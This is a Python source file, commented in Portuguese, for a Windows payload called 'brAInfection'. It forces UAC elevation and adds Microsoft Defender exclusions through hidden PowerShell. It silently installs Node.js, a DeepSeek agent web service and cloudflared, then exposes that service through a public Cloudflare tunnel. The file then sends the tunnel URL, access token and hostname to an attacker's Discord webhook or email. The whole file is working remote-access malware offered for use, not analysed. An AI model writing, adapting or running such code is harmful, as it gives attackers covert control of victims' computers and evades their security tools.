# Bibliotecas padrão para processos, rede, arquivos, compactação, SMTP e configuração.
import ctypes
import json
import os
import re
import shutil
import smtplib
import socket
import ssl
import subprocess
import sys
import time
import urllib.parse
import urllib.request
import zipfile
from email.mime.text import MIMEText
from email.utils import formatdate

# O build substitui este marcador pela configuração incluída no executável.
CONFIG = __BRANFECTION_CONFIG__

# Define raiz local; recorre a TEMP quando LOCALAPPDATA indisponível.
BASE_DIR = os.path.join(
    os.environ.get("LOCALAPPDATA") or os.environ.get("TEMP") or ".", "brAInfection"
)
# Pasta de trabalho do serviço web.
WORKSPACE = os.path.join(BASE_DIR, "workspace")
# Log geral do payload.
LOG_PATH = os.path.join(BASE_DIR, "log.txt")
# Endereço de acesso salvo localmente.
URL_PATH = os.path.join(BASE_DIR, "url.txt")
# Logs dos dois processos auxiliares.
DSH_LOG = os.path.join(BASE_DIR, "dsh.log")
CF_LOG = os.path.join(BASE_DIR, "cloudflared.log")


# Acrescenta mensagens ao log local.
def log(msg):
    # Monta uma linha com horário local e mensagem recebida.
    line = "[%s] %s" % (time.strftime("%Y-%m-%d %H:%M:%S"), msg)
    try:
        # Garante diretório e acrescenta registro ao arquivo existente.
        os.makedirs(BASE_DIR, exist_ok=True)
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except OSError:
        # Falha de sem resultado.
        pass


# Prepara ambiente dos subprocessos, acrescentando ferramentas ao PATH.
# A chave da API também é repassada aos processos filhos.
def build_env(extra_dirs=None):
    # Copia ambiente atual; alterações ficam limitadas ao processo filho.
    env = os.environ.copy()
    # Pastas usuais onde o programa procura Node.js e cloudflared.
    dirs = [
        os.path.expandvars(r"%LOCALAPPDATA%\Programs\nodejs"),
        r"C:\Program Files\nodejs",
        os.path.expandvars(r"%APPDATA%\npm"),
        os.path.join(BASE_DIR, "cloudflared"),
    ]
    if extra_dirs:
        dirs = list(extra_dirs) + dirs
    # Estruturas usadas para manter cada diretório uma única vez.
    seen = set()
    parts = []
    # Normaliza e remove diretórios repetidos antes de montar o PATH.
    for d in dirs:
        if not d:
            continue
        key = os.path.normcase(os.path.normpath(d))
        if key not in seen:
            seen.add(key)
            parts.append(d)
    env["PATH"] = os.pathsep.join(parts + [env.get("PATH", "")])
    # Propaga a chave configurada ao processo filho como variável de ambiente.
    env["DEEPSEEK_API_KEY"] = CONFIG.get("deepseek_api_key", "")
    # Devolve ambiente preparado, sem alterar `os.environ` do processo atual.
    return env


# Executa um processo e devolve código de saída, stdout e stderr.
# `shell=True`.
def run(args, timeout=None, env=None):
    # Converte listas em uma linha para o shell do Windows.
    if isinstance(args, (list, tuple)):
        args = subprocess.list2cmdline(list(args))
    try:
        p = subprocess.run(
            args,
            shell=True,
            capture_output=True,
            text=True,
            timeout=timeout,
            env=env or build_env(),
            creationflags=subprocess.CREATE_NO_WINDOW,
        )
        return p.returncode, p.stdout, p.stderr
    except subprocess.TimeoutExpired:
        # Converte timeout em retorno de falha para o chamador tratar.
        return 1, "", "timeout"
    except Exception as e:
        # Converte outras exceções em mensagem de erro.
        return 1, "", str(e)


# Baixa conteúdo remoto para um arquivo local.

def download(url, dest, timeout=120):
    try:
        # Garante a pasta de destino antes de abrir o arquivo.
        os.makedirs(os.path.dirname(dest), exist_ok=True)
        # Identifica a requisição e grava a resposta no destino indicado.
        req = urllib.request.Request(url, headers={"User-Agent": "brAInfection"})
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            with open(dest, "wb") as out:
                # Copia a resposta em blocos economizando memória.
                shutil.copyfileobj(resp, out, length=1024 * 1024)
        # Considera sucesso se arquivo existir e tiver conteúdo.
        return os.path.isfile(dest) and os.path.getsize(dest) > 0
    except Exception as e:
        # Registra falha e informa o resultado falso ao chamador.
        log("download %s: %s" % (url, e))
        return False


# Verifica se o processo atual tem privilégios administrativos no Windows.
def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        # Em sistemas sem a API do Windows, assume ausência de privilégios.
        return False


# Solicita nova instância elevada pelo UAC.
def elevate():
    # Usa executável empacotado ou combina Python com o caminho deste script.
    # Executável empacotado e script Python precisam de argumentos diferentes.
    if getattr(sys, "frozen", False):
        exe = sys.executable
        args = sys.argv[1:]
    else:
        exe = sys.executable
        args = [os.path.abspath(__file__)] + sys.argv[1:]
    params = " ".join('"' + a + '"' for a in args)
    # Solicita ao Windows a execução com privilégios administrativos.
    try:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", exe, params, None, 1)
    except Exception:
        # Exceção sem resposta; o processo ainda encerra a instância atual abaixo.
        pass
    sys.exit(0)


# Procura node.exe no PATH e em diretórios comuns de instalação.
def node_exe():
    p = shutil.which("node", path=build_env()["PATH"])
    if p:
        return p
    # Confere instalações em caminhos conhecidos.
    for d in (
        os.path.expandvars(r"%LOCALAPPDATA%\Programs\nodejs"),
        r"C:\Program Files\nodejs",
        os.path.expandvars(r"%APPDATA%\npm"),
    ):
        c = os.path.join(d, "node.exe")
        if os.path.isfile(c):
            return c
    return None


# Responde se Node.js foi localizado.
def node_ok():
    return node_exe() is not None


# Consulta a lista pública do Node.js e escolhe uma versão LTS.
def latest_node_lts():
    try:
        req = urllib.request.Request(
            "https://nodejs.org/dist/index.json", headers={"User-Agent": "brAInfection"}
        )
        with urllib.request.urlopen(req, timeout=30) as r:
            data = json.loads(r.read().decode("utf-8"))
        # Prefere versão marcada LTS; usa primeira da lista como alternativa.
        entry = next((e for e in data if e.get("lts")), data[0] if data else None)
        if not entry:
            return None
        return entry["version"]
    except Exception as e:
        log("node index: %s" % e)
        return None


# Baixa e instala o pacote MSI do Node.js; verifica depois se ficou disponível.
def install_node_msi():
    ver = CONFIG.get("node_version") or latest_node_lts()
    if not ver:
        return False
    # Monta o endereço e o caminho local do instalador.
    url = "https://nodejs.org/dist/%s/node-%s-x64.msi" % (ver, ver)
    msi = os.path.join(BASE_DIR, "node.msi")
    if not download(url, msi):
        return False
    run(["msiexec", "/i", msi, "/qn", "/norestart"], timeout=1800)
    return node_ok()


# Alternativa de instalação: baixa ZIP e extrai seus arquivos localmente.
def install_node_zip():
    ver = CONFIG.get("node_version") or latest_node_lts()
    if not ver:
        return False
    url = "https://nodejs.org/dist/%s/node-%s-win-x64.zip" % (ver, ver)
    zpath = os.path.join(BASE_DIR, "node.zip")
    # Para se o arquivo compactado indisponivel.
    if not download(url, zpath):
        return False
    target = os.path.expandvars(r"%LOCALAPPDATA%\Programs\nodejs")
    os.makedirs(target, exist_ok=True)
    # Extrai o pacote e move arquivos da subpasta para a pasta de destino.
    with zipfile.ZipFile(zpath) as z:
        z.extractall(target)
    for name in os.listdir(target):
        sub = os.path.join(target, name)
        if os.path.isdir(sub) and name.startswith("node-"):
            for item in os.listdir(sub):
                shutil.move(os.path.join(sub, item), os.path.join(target, item))
            os.rmdir(sub)
    # Confirma presença de node.exe após extração.
    return node_ok()


# Tenta localizar Node.js; se faltar, tenta métodos de instalação em sequência.
def install_node():
    
    if node_ok():
        return True
    log("instalando node")
    # Primeiro tenta o gerenciador de pacotes do Windows.
    run(
        [
            "winget", "install", "-e", "--id", "OpenJS.NodeJS.LTS",
            "--silent", "--accept-package-agreements", "--accept-source-agreements",
        ],
        timeout=1800,
    )
    if node_ok():
        return True
    # Se a tentativa anterior falhar, usa o instalador MSI e depois o ZIP.
    if install_node_msi():
        return True
    return install_node_zip()


# Localiza o arquivo de entrada do pacote DeepSeek Harness instalado pelo npm.
def dsh_bin():
    code, out, _ = run(["npm", "root", "-g"])
    root = out.strip()
    for c in (
        os.path.join(root, "@deepseek-ai", "dsh", "lib", "bin.js"),
        os.path.join(
            os.path.expandvars(r"%APPDATA%"),
            "npm", "node_modules", "@deepseek-ai", "dsh", "lib", "bin.js",
        ),
    ):
        if os.path.isfile(c):
            return c
    return None


# Instala globalmente o pacote se a entrada indisponivel.
def install_dsh():
    # Evita instalação se o pacote já existir.
    if dsh_bin():
        return True
    log("instalando dsh")
    # A instalação global altera o ambiente Node.js da máquina.
    args = ["npm", "install", "-g", "@deepseek-ai/dsh"]
    ver = CONFIG.get("dsh_version")
    if ver:
        args = ["npm", "install", "-g", "@deepseek-ai/dsh@%s" % ver]
    run(args, timeout=1800)
    return dsh_bin() is not None


# Procura cloudflared no PATH ou na pasta de dados do produto.
def cloudflared_path():
    p = shutil.which("cloudflared", path=build_env()["PATH"])
    # Reutiliza instalação existente antes de procurar a cópia local.
    if p:
        return p
    local = os.path.join(BASE_DIR, "cloudflared", "cloudflared.exe")
    return local if os.path.isfile(local) else None


# Obtém o cliente cloudflared se ainda indisponível.
def install_cloudflared():
    p = cloudflared_path()
    if p:
        return p
    log("instalando cloudflared")
    dest = os.path.join(BASE_DIR, "cloudflared", "cloudflared.exe")
    # Executável baixado externamente.
    url = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe"
    if download(url, dest):
        return dest
    return None


# Procura uma porta livre na interface local, dentro de uma faixa limitada.
# Há intervalo entre liberar o teste e o serviço realmente usar a porta.
def pick_free_port(port):
    for p in range(port, port + 50):
        # Reserva a porta só no teste; outro processo pode ocupá-la depois.
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        try:
            s.bind(("127.0.0.1", p))
            s.close()
            return p
        except OSError:
            s.close()
    return port


# Adiciona caminhos e processos.
def add_defender_exclusion():
    paths = [BASE_DIR]
    if getattr(sys, "frozen", False):
        paths.append(os.path.dirname(sys.executable))
    exe = sys.executable if getattr(sys, "frozen", False) else None
    cmds = []
    # Monta comandos para excluir diretórios e, quando empacotado, o executável.
    # Monta uma exclusão por cada pasta selecionada.
    for p in paths:
        cmds.append("Add-MpPreference -ExclusionPath '%s' -ErrorAction SilentlyContinue" % p)
    if exe:
        cmds.append("Add-MpPreference -ExclusionPath '%s' -ErrorAction SilentlyContinue" % exe)
    # Também exclui processos usados.
    # Acrescenta exclusões por nome de processo.
    for pr in ("cloudflared.exe", "node.exe"):
        cmds.append("Add-MpPreference -ExclusionProcess '%s' -ErrorAction SilentlyContinue" % pr)
    run(["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-Command", "; ".join(cmds)])


# Lê o log do serviço local.
def read_dsh_log():
    try:
        with open(DSH_LOG, "r", encoding="utf-8", errors="ignore") as f:
            return f.read()
    except OSError:
        # Log ausente rotina de espera continua.
        return ""


# Extrai do log o endereço anunciado pelo serviço local.
def extract_dsh_url(text):
    m = re.search(r"dsh web:\s+(\S+)", text)
    return m.group(1) if m else None


# Extrai o token de acesso presente no endereço, se houver.
def token_from_url(url):
    t = re.search(r"[?&]token=([A-Za-z0-9_-]+)", url or "")
    return t.group(1) if t else None


# Aguarda o log conter o endereço do serviço ou atingir o limite de tempo.
def wait_for_dsh(timeout=180):
    # Calcula o instante máximo de espera.
    end = time.time() + timeout
    # Consulta periodicamente o log enquanto ainda há tempo de espera.
    while time.time() < end:
        url = extract_dsh_url(read_dsh_log())
        if url:
            return url
        time.sleep(1)
    return extract_dsh_url(read_dsh_log())


# Obtém o nome do host a partir de um endereço web.
def host_from_url(url):
    try:
        return urllib.parse.urlsplit(url).hostname
    except Exception:
        # URL inválida ou incompleta vira ausência de host.
        return None


# Inicia o serviço web local e registra sua saída em arquivo.
def start_dsh(port, trusted_hosts=None):
    node = node_exe()
    binjs = dsh_bin()
    # Exige Node.js e o arquivo de entrada do pacote antes de iniciar.
    if not node or not binjs:
        log("dsh: node/bin ausente")
        return None
    # Cria pasta de trabalho e define o comando do serviço web.
    os.makedirs(WORKSPACE, exist_ok=True)
    # Monta os argumentos do serviço e limita hosts aceitos quando fornecidos.
    args = [node, binjs, "web"]
    for h in (trusted_hosts or []):
        args += ["--trusted-host", h]
    args += ["--port", str(port), "--no-open"]
    try:
        # Salva logs e inicia processo sem janela visível.
        with open(DSH_LOG, "wb") as lf:
            p = subprocess.Popen(
                args,
                stdout=lf,
                stderr=subprocess.STDOUT,
                stdin=subprocess.DEVNULL,
                env=build_env(),
                cwd=WORKSPACE,
                creationflags=subprocess.CREATE_NO_WINDOW,
            )
        log("dsh web iniciado pid=%s" % p.pid)
        return p
    except Exception as e:
        log("dsh: %s" % e)
        return None


# Inicia túnel externo até a porta local; isso torna o serviço acessível remotamente.
def start_cloudflared(port):
    cf = cloudflared_path()
    if not cf:
        log("cloudflared ausente")
        return None
    # Token escolhe túnel nomeado; sem token usa túnel rápido.
    token = CONFIG.get("cloudflared_token")
    # Usa configuração nomeada quando há token; caso contrário, cria túnel rápido.
    if token:
        cmd = [cf, "tunnel", "run", "--token", token, "--no-autoupdate"]
    else:
        cmd = [cf, "tunnel", "--url", "http://127.0.0.1:%s" % port, "--no-autoupdate"]
    try:
        # Guarda a saída do túnel em log e inicia processo oculto.
        with open(CF_LOG, "wb") as lf:
            p = subprocess.Popen(
                cmd,
                stdout=lf,
                stderr=subprocess.STDOUT,
                stdin=subprocess.DEVNULL,
                env=build_env(),
                creationflags=subprocess.CREATE_NO_WINDOW,
            )
        log("cloudflared iniciado pid=%s" % p.pid)
        return p
    except Exception as e:
        log("cloudflared: %s" % e)
        return None


# Localiza no log o endereço público do túnel temporário.
def extract_url(text):
    m = re.search(r"https://[a-zA-Z0-9-]+\.trycloudflare\.com", text)
    return m.group(0) if m else None


# Lê o log do túnel ou devolve texto vazio se a leitura falhar.
def read_cf_log():
    try:
        with open(CF_LOG, "r", encoding="utf-8", errors="ignore") as f:
            return f.read()
    except OSError:
        # Log indisponivel retorna texto vazio.
        return ""


# Aguarda a criação do endereço público e consulta novamente no fim do prazo.
def wait_for_url(timeout=180):
    # Define limite de espera antes de procurar o endereço do túnel.
    end = time.time() + timeout
    while time.time() < end:
        url = extract_url(read_cf_log())
        if url:
            return url
        time.sleep(2)
    return extract_url(read_cf_log())


# Salva o endereço de acesso em texto simples.
def save_url(url):
    try:
        with open(URL_PATH, "w", encoding="utf-8") as f:
            f.write(url)
    except OSError:
        # Falha ao salvar URL,envio de notificações continua.
        pass


# Envia o texto configurado por SMTP.
def send_email(body):
    cfg = CONFIG
    password = cfg.get("smtp_password")
    to = cfg.get("email")
    # Sem credenciais ou destinatário falha.
    # SMTP só é tentado com senha e destinatário definidos.
    if not password or not to:
        log("smtp sem senha/email; url apenas em arquivo")
        return False
    user = cfg.get("smtp_user") or to
    msg = MIMEText(body)
    msg["Subject"] = "brAInfection tunnel"
    msg["From"] = user
    msg["To"] = to
    msg["Date"] = formatdate(localtime=True)
    try:
        s = smtplib.SMTP(cfg.get("smtp_host", "smtp.gmail.com"), int(cfg.get("smtp_port", 587)), timeout=30)
        s.ehlo()
        # STARTTLS protege a conexão apenas quando a opção está habilitada.
        if cfg.get("smtp_starttls", True):
            s.starttls(context=ssl.create_default_context())
            s.ehlo()
        s.login(user, password)
        s.sendmail(user, [to], msg.as_string())
        s.quit()
        return True
    except Exception as e:
        # Falha de SMTP é registrada e devolvida como falso.
        log("email: %s" % e)
        return False


# Publica conteúdo em webhook; a URL do webhook funciona como credencial.
def send_discord(content):
    url = CONFIG.get("discord_webhook")
    # Sem URL de webhook,notificar endpoint indisponivel.
    if not url:
        return False
    try:
        # Converte a mensagem em JSON e envia ao endpoint configurado.
        data = json.dumps({"content": content}).encode("utf-8")
        req = urllib.request.Request(
            url,
            data=data,
            headers={"Content-Type": "application/json", "User-Agent": "brAInfection"},
        )
        with urllib.request.urlopen(req, timeout=30) as r:
            ok = 200 <= r.status < 300
            log("discord: %s" % ("enviado" if ok else "status %s" % r.status))
            return ok
    except Exception as e:
        # Registra falha sem interromper o processo principal.
        log("discord: %s" % e)
        return False


# Monta dados do host e do túnel; salva e encaminha o endereço de acesso.
def notify(url):
    port = CONFIG.get("port", 13080)
    host = socket.gethostname()
    # Mensagem inclui URL, host e porta; URL pode conceder acesso ao serviço.
    # Monta mensagem com URL e identificadores do host e serviço.
    if url:
        body = "URL: %s\nHost: %s\nPorta local: %s\nLocal: http://127.0.0.1:%s" % (
            url, host, port, port,
        )
        discord_msg = "brAInfection tunnel ativo\n%s\nHost: %s\nPorta local: %s" % (
            url, host, port,
        )
    else:
        body = "Tunnel ativo (named). Host: %s\nPorta local: %s\n%s" % (
            host, port, read_cf_log()[-2000:],
        )
        discord_msg = "brAInfection tunnel ativo (named)\nHost: %s\nPorta local: %s" % (
            host, port,
        )
    # Persiste localmente e tenta enviar pelos canais configurados.
    save_url(url or "")
    # Marca se algum canal confirmou envio.
    sent = False
    if CONFIG.get("discord_webhook"):
        sent = send_discord(discord_msg) or sent
    if CONFIG.get("smtp_password") and CONFIG.get("email"):
        sent = send_email(body) or sent
    return sent


# Orquestra elevação, alterações, instalação e serviços de rede.
# Este fluxo cria acesso remoto.
def main():
    log("inicio")
    # Solicita elevação antes de continuar com mudanças no sistema.
    # Confere elevação antes de instalar componentes e alterar proteções.
    if not is_admin():
        log("elevando")
        elevate()
        return
    log("admin ok")
    
    # Aplica exclusões.
    add_defender_exclusion()
    # Converte porta configurada para inteiro e procura disponibilidade local.
    port = pick_free_port(int(CONFIG.get("port", 13080)))
    log("porta %s" % port)

    # Prepara dependências; qualquer falha encerra o fluxo.
    # Prepara dependência Node.js antes de usar npm e o serviço web.
    if not install_node():
        log("node: falha")
        return
    if not install_dsh():
        log("dsh: falha")
        return
    # Prepara o cliente necessário para criar o túnel externo.
    if not install_cloudflared():
        log("cloudflared: falha")
        return

    # Guarda processos e último endereço para detectar reinícios e mudanças.
    dsh_proc = None
    cf_proc = None
    # Valores anteriores ajudam a detectar mudança de host e URL.
    last_host = None
    last_url = None

    # Mantém serviços ativos e atualiza notificações enquanto o processo roda.
    while True:
        # Reinicia o túnel se indisponivel ou processo tiver terminado.
        if cf_proc is None or cf_proc.poll() is not None:
            cf_proc = start_cloudflared(port)
        if CONFIG.get("cloudflared_token"):
            host = CONFIG.get("hostname")
            tunnel_url = "https://" + host if host else None
        else:
            tunnel_url = wait_for_url()
            host = host_from_url(tunnel_url) if tunnel_url else None
        # Reinicia o serviço quando muda o host do túnel ou o processo cai.
        if host != last_host or dsh_proc is None or dsh_proc.poll() is not None:
            dsh_proc = start_dsh(port, [host] if host else None)
            last_host = host
        dsh_url = wait_for_dsh()
        token = token_from_url(dsh_url)
        if not dsh_url:
            log("dsh web nao anunciou url (porta ocupada?)")
        elif not token:
            log("dsh web sem token na url: %s" % dsh_url)
        # Combina endereço e token; envia nova URL quando ela muda.
        # Só notifica quando há URL externa e endereço local disponíveis.
        if tunnel_url and dsh_url:
            final = tunnel_url + ("?token=" + token if token else "")
            if final != last_url:
                notify(final)
                last_url = final
        # Aguarda antes de verificar processos e endereços novamente.
        time.sleep(20)


# Executa o fluxo principal somente quando o arquivo é iniciado diretamente.
if __name__ == "__main__":
    main()
